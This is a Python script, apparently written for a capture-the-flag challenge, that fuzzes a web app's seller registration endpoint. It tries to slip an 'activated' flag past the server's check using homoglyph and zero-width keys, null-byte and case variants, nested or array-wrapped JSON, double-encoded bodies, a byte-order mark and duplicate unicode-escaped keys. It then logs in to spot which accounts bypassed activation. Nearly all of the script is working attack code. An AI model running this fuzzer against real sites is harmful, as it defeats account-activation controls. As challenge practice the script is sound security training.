import requests, json, itertools, sys

BASE = "http://k23cb3ed9be5ca4145b79cab0f5dab33a.playat.flagyard.com"
s = requests.Session()

def reg(uname, body_str):
    r = s.post(f"{BASE}/register/seller", data=body_str, headers={"Content-Type":"application/json"}, timeout=15)
    return r.status_code, r.text.strip()

def login(uname, pw="p"):
    r = s.post(f"{BASE}/login/seller", json={"username":uname,"password":pw}, timeout=15)
    return r.status_code, r.text.strip()

tests = []

i = 0
def add(body, uname=None):
    global i
    i += 1
    if uname is None:
        uname = f"fz{i}"
    body = body.replace("__U__", uname)
    tests.append((uname, body))

homoglyphs = [
    "аctivated",  # cyrillic a
    "activated​",  # zero width space
    "ａctivated",  # fullwidth a
    "activated\\u0000",  # null byte suffix (json escape)
    " activated",
    "ACTIVATED",
    "Activated",
    "aCtivated",
]
for hk in homoglyphs:
    add('{"username":"__U__","password":"p","bio":"b","activated":false,"%s":true}' % hk)

add('{"data":{"username":"__U__","password":"p","bio":"b","activated":true}}')
add('{"user":{"username":"__U__","password":"p","bio":"b","activated":false},"activated":true}')
add('[{"username":"__U__","password":"p","bio":"b","activated":false}]')
add(json.dumps(json.dumps({"username":"__U__","password":"p","bio":"b","activated":False})))
add('﻿{"username":"__U__","password":"p","bio":"b","activated":false}')
add('{"username":"__U__","password":"p","bio":"b","\\u0061ctivated":false,"activated":true}')
add('{"username":"__U__","password":"p","bio":"b","activated":true,"\\u0061ctivated":false}')

results = []
for uname, body in tests:
    try:
        code, text = reg(uname, body)
    except Exception as e:
        results.append((uname, body, f"EXC:{e}", None))
        continue
    ltext = None
    if "completed" in text.lower() or "redirect" in text.lower():
        try:
            lcode, ltext = login(uname)
        except Exception as e:
            ltext = f"EXC:{e}"
    results.append((uname, body, f"{code}:{text[:80]}", ltext))

for uname, body, regres, loginres in results:
    flag = ""
    if loginres and "not activated" not in (loginres or "") and "Check your credentials" not in (loginres or ""):
        flag = " <<<< ANOMALY"
    print(f"[{uname}] body={body[:90]!r}\n   reg={regres}\n   login={loginres}{flag}\n")
